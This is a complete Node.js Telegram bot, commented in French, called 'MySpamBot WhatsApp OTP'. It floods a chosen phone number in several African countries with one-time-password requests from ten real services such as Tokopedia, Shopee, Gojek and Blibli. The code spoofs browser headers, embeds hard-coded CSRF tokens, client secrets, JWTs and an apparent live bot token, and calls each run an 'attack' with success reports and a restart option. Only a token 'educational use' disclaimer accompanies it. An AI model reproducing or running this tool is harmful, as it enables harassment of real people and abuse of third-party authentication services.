const TelegramBot = require('node-telegram-bot-api');
const axios = require('axios');
const moment = require('moment');
const { v4: uuidv4 } = require('uuid');
const FormData = require('form-data');
const qs = require('qs');

// Configuration du bot
const token = '7318641617:AAGyXdiKGZUKRe9ZzL41lJvyBbwOymABm1A';
const bot = new TelegramBot(token, { polling: true });

// États des utilisateurs
const userStates = new Map();

// Configuration des pays africains demandés
const supportedCountries = {
  'ML': { code: '223', name: 'Mali', flag: '🇲🇱' },
  'CI': { code: '225', name: 'Côte d\'Ivoire', flag: '🇨🇮' },
  'SN': { code: '221', name: 'Sénégal', flag: '🇸🇳' },
  'CD': { code: '243', name: 'RDC', flag: '🇨🇩' },
  'BF': { code: '226', name: 'Burkina Faso', flag: '🇧🇫' }
};

// User agents aléatoires
const userAgents = [
  'Mozilla/5.0 (Linux; Android 10; SM-G975F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/81.0.4044.117 Mobile Safari/537.36',
  'Mozilla/5.0 (Linux; Android 9; SM-G960F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/81.0.4044.117 Mobile Safari/537.36',
  'Mozilla/5.0 (Linux; Android 8.0; SM-G955U) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/81.0.4044.117 Mobile Safari/537.36',
  'Mozilla/5.0 (iPhone; CPU iPhone OS 13_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/13.0.4 Mobile/15E148 Safari/604.1'
];

// Fonctions utilitaires
function getRandomUserAgent() {
  return userAgents[Math.floor(Math.random() * userAgents.length)];
}

function formatPhoneNumber(phoneNumber, countryCode) {
  const cleaned = phoneNumber.replace(/\D/g, '');
  // Pour les pays africains, on garde le format international
  return cleaned.startsWith(countryCode) ? cleaned : `${countryCode}${cleaned}`;
}

async function sendTypingAction(chatId, duration = 2000) {
  await bot.sendChatAction(chatId, 'typing');
  await new Promise(resolve => setTimeout(resolve, duration));
}

// ============================================================================
// SERVICES OTP WHATSAPP - Reproduction exacte des services du main.py
// ============================================================================

async function sendTokopediaOTP(phone, chatId) {
  try {
    const headers = {
      'User-Agent': getRandomUserAgent(),
      'Accept-Encoding': 'gzip, deflate',
      'Connection': 'keep-alive',
      'Origin': 'https://accounts.tokopedia.com',
      'Accept': 'application/json, text/javascript, */*; q=0.01',
      'X-Requested-With': 'XMLHttpRequest',
      'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'
    };

    // Obtenir le token d'abord
    const tokenResponse = await axios.get(
      `https://accounts.tokopedia.com/otp/c/page?otp_type=116&msisdn=${phone}&ld=https%3A%2F%2Faccounts.tokopedia.com%2Fregister%3Ftype%3Dphone%26phone%3D${phone}%26status%3DeyJrIjp0cnVlLCJtIjp0cnVlLCJzIjpmYWxzZSwiYm90IjpmYWxzZSwiZ2MiOmZhbHNlfQ%253D%253D`,
      { headers }
    );

    const tokenMatch = tokenResponse.data.match(/<input id="Token" value="(.*?)" type="hidden">/);
    const token = tokenMatch ? tokenMatch[1] : 'default_token';

    const data = new URLSearchParams({
      'otp_type': '116',
      'msisdn': phone,
      'tk': token,
      'email': '',
      'original_param': '',
      'user_id': '',
      'signature': '',
      'number_otp_digit': '6'
    });

    await axios.post('https://accounts.tokopedia.com/otp/c/ajax/request-wa', data, { headers });
    return { success: true, service: 'Tokopedia' };
  } catch (error) {
    return { success: false, service: 'Tokopedia', error: error.message };
  }
}

async function sendShopeeOTP(phone, countryCode, chatId) {
  try {
    const c = formatPhoneNumber(phone, countryCode);
    const data = {
      phone: c,
      force_channel: "true",
      operation: 7,
      channel: 2,
      supported_channels: [1, 2, 3]
    };

    const headers = {
      'Host': 'shopee.co.id',
      'content-length': JSON.stringify(data).length.toString(),
      'sec-ch-ua': '"Google Chrome";v="107", "Chromium";v="107", "Not=A?Brand";v="24"',
      'sec-ch-ua-mobile': '?1',
      'user-agent': getRandomUserAgent(),
      'x-api-source': 'rweb',
      'content-type': 'application/json',
      'accept': 'application/json',
      'x-shopee-language': 'id',
      'x-requested-with': 'XMLHttpRequest',
      'save-data': 'on',
      'x-csrftoken': 'I8eSRy1l27NAL6ES8c9l05vVmpJMp8wd',
      'sec-ch-ua-platform': 'Android',
      'origin': 'https://shopee.co.id',
      'sec-fetch-site': 'same-origin',
      'sec-fetch-mode': 'cors',
      'sec-fetch-dest': 'empty',
      'referer': 'https://shopee.co.id/buyer/login/otp'
    };

    await axios.post('https://shopee.co.id/api/v4/otp/send_vcode', data, { headers });
    return { success: true, service: 'Shopee' };
  } catch (error) {
    return { success: false, service: 'Shopee', error: error.message };
  }
}

async function sendKlikwaOTP(phone, countryCode, chatId) {
  try {
    const b = phone.replace(/\D/g, '');
    const data = { number: `+62${b}` };

    const headers = {
      'user-agent': getRandomUserAgent(),
      'Authorization': 'Basic QjMzOkZSMzM='
    };

    await axios.post('https://api.klikwa.net/v1/number/sendotp', data, { headers });
    return { success: true, service: 'Klikwa' };
  } catch (error) {
    return { success: false, service: 'Klikwa', error: error.message };
  }
}

async function sendPayfazzOTP(phone, chatId) {
  try {
    const data = { phone: `0${phone}` };
    const headers = {
      'Host': 'api.payfazz.com',
      'content-length': '17',
      'accept': '*/*',
      'origin': 'https://www.payfazz.com',
      'user-agent': getRandomUserAgent(),
      'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
      'referer': 'http://www.payfazz.com/register/BEN6ZF74XL'
    };

    await axios.post('https://api.payfazz.com/v2/phoneVerifications', data, { headers });
    return { success: true, service: 'Payfazz' };
  } catch (error) {
    return { success: false, service: 'Payfazz', error: error.message };
  }
}

async function sendGojekOTP(phone, countryCode, chatId) {
  try {
    const b = phone.replace(/\D/g, '');
    const c = `62${b}`;
    const data = {
      email: `nsjwwiwiwisnsnn12@gmail.com`,
      name: "akuinginterbang12",
      phone: c,
      signed_up_country: "ID"
    };

    const headers = {
      'X-Session-ID': uuidv4(),
      'X-Platform': 'Android',
      'X-UniqueId': '8606f4e3b85968fd',
      'X-AppVersion': '3.52.2',
      'X-AppId': 'com.gojek.app',
      'Accept': 'application/json',
      'Authorization': 'Bearer',
      'X-User-Type': 'customer',
      'Accept-Language': 'id-ID',
      'X-User-Locale': 'id_ID',
      'Host': 'api.gojekapi.com',
      'Connection': 'Keep-Alive',
      'User-Agent': 'okhttp/3.12.1'
    };

    await axios.post('https://api.gojekapi.com/v5/customers', data, { headers });
    return { success: true, service: 'Gojek' };
  } catch (error) {
    return { success: false, service: 'Gojek', error: error.message };
  }
}

async function sendIndihomeOTP(phone, chatId) {
  try {
    const data = { type: 'hp', msisdn: phone };
    await axios.post('https://sobat.indihome.co.id/ajaxreg/msisdnGetOtp', data);
    return { success: true, service: 'Indihome' };
  } catch (error) {
    return { success: false, service: 'Indihome', error: error.message };
  }
}

async function sendBlibliOTP(phone, chatId) {
  try {
    const data = { username: `0${phone}` };
    const headers = {
      'Host': 'www.blibli.com',
      'content-length': JSON.stringify(data).length.toString(),
      'accept': 'application/json, text/plain, */*',
      'content-type': 'application/json;charset=UTF-8',
      'sec-ch-ua-mobile': '?1',
      'user-agent': getRandomUserAgent(),
      'sec-ch-ua-platform': 'Android',
      'origin': 'https://www.blibli.com',
      'sec-fetch-site': 'same-origin',
      'sec-fetch-mode': 'cors',
      'sec-fetch-dest': 'empty',
      'referer': `https://www.blibli.com/login?ref=&logonId=0${phone}`
    };

    await axios.post('https://www.blibli.com/backend/common/users/_request-otp', data, { headers });
    return { success: true, service: 'Blibli' };
  } catch (error) {
    return { success: false, service: 'Blibli', error: error.message };
  }
}

async function sendAlodokterOTP(phone, chatId) {
  try {
    const data = { user: { phone: `0${phone}` } };
    const headers = {
      'Host': 'www.alodokter.com',
      'content-length': JSON.stringify(data).length.toString(),
      'x-csrf-token': 'UG8hv2kV0R2CatKLXYPzT1isPZuGHVJi8sjnubFFdU1YvsHKrmIyRz6itHgNYuuBbbgSsCmfJWktrsfSC9SaGA==',
      'sec-ch-ua-mobile': '?1',
      'user-agent': getRandomUserAgent(),
      'content-type': 'application/json',
      'accept': 'application/json',
      'save-data': 'on',
      'origin': 'https://www.alodokter.com',
      'sec-fetch-site': 'same-origin',
      'sec-fetch-mode': 'cors',
      'sec-fetch-dest': 'empty',
      'referer': 'https://www.alodokter.com/login-alodokter'
    };

    await axios.post('https://www.alodokter.com/login-with-phone-number', data, { headers });
    return { success: true, service: 'Alodokter' };
  } catch (error) {
    return { success: false, service: 'Alodokter', error: error.message };
  }
}

async function sendBukuWarungOTP(phone, chatId) {
  try {
    const data = {
      action: "LOGIN_OTP",
      countryCode: "+62",
      deviceId: "test-1",
      method: "WA",
      phone: phone,
      clientId: "2e3570c6-317e-4524-b284-980e5a4335b6",
      clientSecret: "S81VsdrwNUN23YARAL54MFjB2JSV2TLn"
    };

    const headers = {
      'Host': 'api-v2.bukuwarung.com',
      'content-length': JSON.stringify(data).length.toString(),
      'sec-ch-ua-mobile': '?1',
      'user-agent': getRandomUserAgent(),
      'content-type': 'application/json',
      'x-app-version-name': 'android',
      'accept': 'application/json, text/plain, */*',
      'x-app-version-code': '3001',
      'buku-origin': 'tokoko-web',
      'sec-ch-ua-platform': 'Android',
      'origin': 'https://tokoko.id',
      'sec-fetch-site': 'cross-site',
      'sec-fetch-mode': 'cors',
      'sec-fetch-dest': 'empty',
      'referer': 'https://tokoko.id/'
    };

    await axios.post('https://api-v2.bukuwarung.com/api/v2/auth/otp/send', data, { headers });
    return { success: true, service: 'BukuWarung' };
  } catch (error) {
    return { success: false, service: 'BukuWarung', error: error.message };
  }
}

async function sendRupaRupaOTP(phone, chatId) {
  try {
    const data = {
      phone: phone,
      action: "register",
      channel: "chat",
      email: "",
      token: "",
      customer_id: "0",
      is_resend: 0
    };

    const headers = {
      'Host': 'wapi.ruparupa.com',
      'content-length': JSON.stringify(data).length.toString(),
      'sec-ch-ua-mobile': '?1',
      'authorization': 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1dWlkIjoiN2JjZTk0N7QtZTMwOS00YjYyLTk1NWItZTJkNTMyNWVmY2U5IiwiaWF0IjoxNjYyMzczNjM2LCJpc3MiOiJ3YXBpLnJ1cGFydXBhIn0.FEO05D4v9bvaU-Kpgo4XvwbIWhbm3uamIDTCsRmm_Gs',
      'content-type': 'application/json',
      'x-company-name': 'odi',
      'accept': 'application/json',
      'informa-b2b': 'false',
      'user-agent': getRandomUserAgent(),
      'user-platform': 'mobile',
      'x-frontend-type': 'mobile',
      'sec-ch-ua-platform': 'Android',
      'origin': 'https://m.ruparupa.com',
      'sec-fetch-site': 'same-site',
      'sec-fetch-mode': 'cors',
      'sec-fetch-dest': 'empty',
      'referer': 'https://m.ruparupa.com/verification?page=otp-choices'
    };

    await axios.post('https://wapi.ruparupa.com/auth/generate-otp', data, { headers });
    return { success: true, service: 'RupaRupa' };
  } catch (error) {
    return { success: false, service: 'RupaRupa', error: error.message };
  }
}

// Fonction pour exécuter tous les services OTP
async function executeAllOTPServices(phone, countryCode, chatId) {
  const services = [
    () => sendTokopediaOTP(phone, chatId),
    () => sendShopeeOTP(phone, countryCode, chatId),
    () => sendKlikwaOTP(phone, countryCode, chatId),
    () => sendPayfazzOTP(phone, chatId),
    () => sendGojekOTP(phone, countryCode, chatId),
    () => sendIndihomeOTP(phone, chatId),
    () => sendBlibliOTP(phone, chatId),
    () => sendAlodokterOTP(phone, chatId),
    () => sendBukuWarungOTP(phone, chatId),
    () => sendRupaRupaOTP(phone, chatId)
  ];

  const results = [];
  let successCount = 0;

  for (const service of services) {
    try {
      await new Promise(resolve => setTimeout(resolve, 1500)); // Délai entre les requêtes
      const result = await service();
      results.push(result);
      if (result.success) successCount++;

      // Envoyer un update pour chaque service
      await bot.sendMessage(chatId, 
        `${result.success ? '✅' : '❌'} ${result.service}: ${result.success ? 'Success' : 'Failed'}`,
        { parse_mode: 'HTML' }
      );

    } catch (error) {
      results.push({ success: false, service: 'Unknown', error: error.message });
      await bot.sendMessage(chatId, `❌ Service Error: ${error.message}`, { parse_mode: 'HTML' });
    }
  }

  return { successCount, total: services.length, results };
}

// Gestion des commandes du bot
bot.onText(/\/start/, async (msg) => {
  const chatId = msg.chat.id;
  
  await sendTypingAction(chatId);
  
  const welcomeMessage = `
🤖 <b>MySpamBot WhatsApp OTP</b> 🤖

<b>Services OTP WhatsApp disponibles:</b>
• Tokopedia • Shopee • Gojek • Blibli
• Indihome • Alodokter • Payfazz • Klikwa
• BukuWarung • RupaRupa

<b>Pays supportés:</b>
🇲🇱 Mali • 🇨🇮 Côte d'Ivoire • 🇸🇳 Sénégal
🇨🇩 RDC • 🇧🇫 Burkina Faso

<b>Commandes:</b>
/start - Démarrer le bot
/spam - Lancer une attaque OTP WhatsApp
/help - Aide et instructions
  `;

  const options = {
    parse_mode: 'HTML',
    reply_markup: {
      keyboard: [
        [{ text: '🚀 Lancer Attaque OTP' }, { text: '🌍 Choisir Pays' }],
        [{ text: '❓ Aide' }, { text: '📊 Statut' }]
      ],
      resize_keyboard: true,
      one_time_keyboard: true
    }
  };

  await bot.sendMessage(chatId, welcomeMessage, options);
});

bot.onText(/🚀 Lancer Attaque OTP|\/spam/, async (msg) => {
  const chatId = msg.chat.id;
  userStates.set(chatId, { state: 'awaiting_country' });

  await sendTypingAction(chatId);

  const countryButtons = [
    [{ text: '🇲🇱 Mali' }, { text: '🇨🇮 Côte d\'Ivoire' }],
    [{ text: '🇸🇳 Sénégal' }, { text: '🇨🇩 RDC' }],
    [{ text: '🇧🇫 Burkina Faso' }],
    [{ text: '❌ Annuler' }]
  ];

  await bot.sendMessage(chatId, '🌍 <b>Choisissez le pays du numéro cible:</b>', {
    parse_mode: 'HTML',
    reply_markup: {
      keyboard: countryButtons,
      resize_keyboard: true,
      one_time_keyboard: true
    }
  });
});

// Gestion de la sélection des pays
const countryHandlers = {
  '🇲🇱 Mali': 'ML', 
  '🇨🇮 Côte d\'Ivoire': 'CI', 
  '🇸🇳 Sénégal': 'SN',
  '🇨🇩 RDC': 'CD', 
  '🇧🇫 Burkina Faso': 'BF'
};

bot.onText(new RegExp(Object.keys(countryHandlers).join('|')), async (msg) => {
  const chatId = msg.chat.id;
  const countryKey = msg.text;
  const countryCode = supportedCountries[countryHandlers[countryKey]].code;
  const countryName = supportedCountries[countryHandlers[countryKey]].name;

  userStates.set(chatId, { 
    state: 'awaiting_number', 
    countryCode: countryCode,
    countryName: countryName
  });

  await sendTypingAction(chatId);
  await bot.sendMessage(chatId, 
    `📱 <b>Entrez le numéro de téléphone pour ${countryKey}:</b>\n\n<code>Sans le code pays +${countryCode}</code>\n\nExemple: 701234567`,
    {
      parse_mode: 'HTML',
      reply_markup: { remove_keyboard: true }
    }
  );
});

// Gestion des messages avec numéros de téléphone
bot.on('message', async (msg) => {
  const chatId = msg.chat.id;
  const text = msg.text;
  const userState = userStates.get(chatId) || {};

  if (userState.state === 'awaiting_number') {
    if (/^\d{7,15}$/.test(text)) {
      const phoneNumber = text;
      const countryCode = userState.countryCode;
      const countryName = userState.countryName;

      await sendTypingAction(chatId);
      
      const confirmMessage = `
<b>✅ Confirmation d'attaque OTP WhatsApp:</b>

📱 <b>Numéro:</b> +${countryCode}${phoneNumber}
🌍 <b>Pays:</b> ${countryName}
🔄 <b>Services:</b> 10 services OTP WhatsApp

<b>Voulez-vous lancer l'attaque?</b>
      `;

      await bot.sendMessage(chatId, confirmMessage, {
        parse_mode: 'HTML',
        reply_markup: {
          keyboard: [[{ text: '✅ Oui, lancer' }, { text: '❌ Annuler' }]],
          resize_keyboard: true,
          one_time_keyboard: true
        }
      });

      userStates.set(chatId, { 
        ...userState, 
        state: 'awaiting_confirmation',
        phoneNumber: phoneNumber
      });

    } else {
      await bot.sendMessage(chatId, 
        '❌ <b>Numéro invalide!</b>\n\nEntrez un numéro valide sans le code pays.\n\nExemple: 701234567',
        { parse_mode: 'HTML' }
      );
    }
  }
  else if (userState.state === 'awaiting_confirmation') {
    if (text === '✅ Oui, lancer') {
      const { phoneNumber, countryCode, countryName } = userState;
      
      await sendTypingAction(chatId);
      await bot.sendMessage(chatId, '🚀 <b>Lancement de l\'attaque OTP WhatsApp...</b>', { 
        parse_mode: 'HTML',
        reply_markup: { remove_keyboard: true }
      });

      // Lancement de l'attaque
      const result = await executeAllOTPServices(phoneNumber, countryCode, chatId);

      // Résumé de l'attaque
      const summary = `
<b>📊 Résumé de l'attaque OTP WhatsApp:</b>

✅ <b>Succès:</b> ${result.successCount}/${result.total}
📱 <b>Numéro:</b> +${countryCode}${phoneNumber}
🌍 <b>Pays:</b> ${countryName}
⏰ <b>Heure:</b> ${moment().format('DD/MM/YYYY HH:mm:ss')}

<b>💡 Conseil:</b> Les OTP WhatsApp peuvent arriver avec un délai de quelques minutes.
      `;

      await bot.sendMessage(chatId, summary, { parse_mode: 'HTML' });

      // Demander si l'utilisateur veut recommencer
      await bot.sendMessage(chatId, '🔄 <b>Voulez-vous lancer une autre attaque?</b>', {
        parse_mode: 'HTML',
        reply_markup: {
          keyboard: [[{ text: '🔄 Recommencer' }, { text: '🏠 Menu principal' }]],
          resize_keyboard: true,
          one_time_keyboard: true
        }
      });

      userStates.set(chatId, { state: 'awaiting_restart' });

    } else if (text === '❌ Annuler') {
      await bot.sendMessage(chatId, '❌ <b>Attaque annulée.</b>', {
        parse_mode: 'HTML',
        reply_markup: { remove_keyboard: true }
      });
      userStates.delete(chatId);
    }
  }
  else if (userState.state === 'awaiting_restart') {
    if (text === '🔄 Recommencer') {
      userStates.set(chatId, { state: 'awaiting_country' });
      
      const countryButtons = [
        [{ text: '🇲🇱 Mali' }, { text: '🇨🇮 Côte d\'Ivoire' }],
        [{ text: '🇸🇳 Sénégal' }, { text: '🇨🇩 RDC' }],
        [{ text: '🇧🇫 Burkina Faso' }],
        [{ text: '❌ Annuler' }]
      ];

      await bot.sendMessage(chatId, '🌍 <b>Choisissez le pays du numéro cible:</b>', {
        parse_mode: 'HTML',
        reply_markup: {
          keyboard: countryButtons,
          resize_keyboard: true,
          one_time_keyboard: true
        }
      });
    } else if (text === '🏠 Menu principal') {
      userStates.delete(chatId);
      bot.onText(/\/start/)(msg);
    }
  }
});

bot.onText(/❓ Aide|\/help/, async (msg) => {
  const chatId = msg.chat.id;
  
  await sendTypingAction(chatId);
  
  const helpText = `
<b>❓ Guide d'utilisation MySpamBot OTP WhatsApp:</b>

1. <b>Démarrer une attaque:</b>
   • Cliquez sur "🚀 Lancer Attaque OTP"
   • Choisissez le pays africain
   • Entrez le numéro de téléphone

2. <b>Format du numéro:</b>
   • Sans le code pays
   • Exemple: Pour le Mali (+223), entrez 701234567

3. <b>Services inclus:</b>
   • Tokopedia, Shopee, Gojek, Blibli
   • Indihome, Alodokter, Payfazz, Klikwa
   • BukuWarung, RupaRupa

4. <b>Fonctionnement:</b>
   • Envoi d'OTP via WhatsApp
   • Rapports en temps réel
   • Support des pays africains

<b>⚠️ Note légale:</b> Utilisez à des fins éducatives uniquement.
L'envoi de spam non sollicité peut être illégal.
  `;

  await bot.sendMessage(chatId, helpText, { parse_mode: 'HTML' });
});

// Gestion des erreurs
bot.on('polling_error', (error) => {
  console.error('Polling error:', error);
});

console.log('🤖 Bot Telegram MySpamBot OTP WhatsApp démarré...');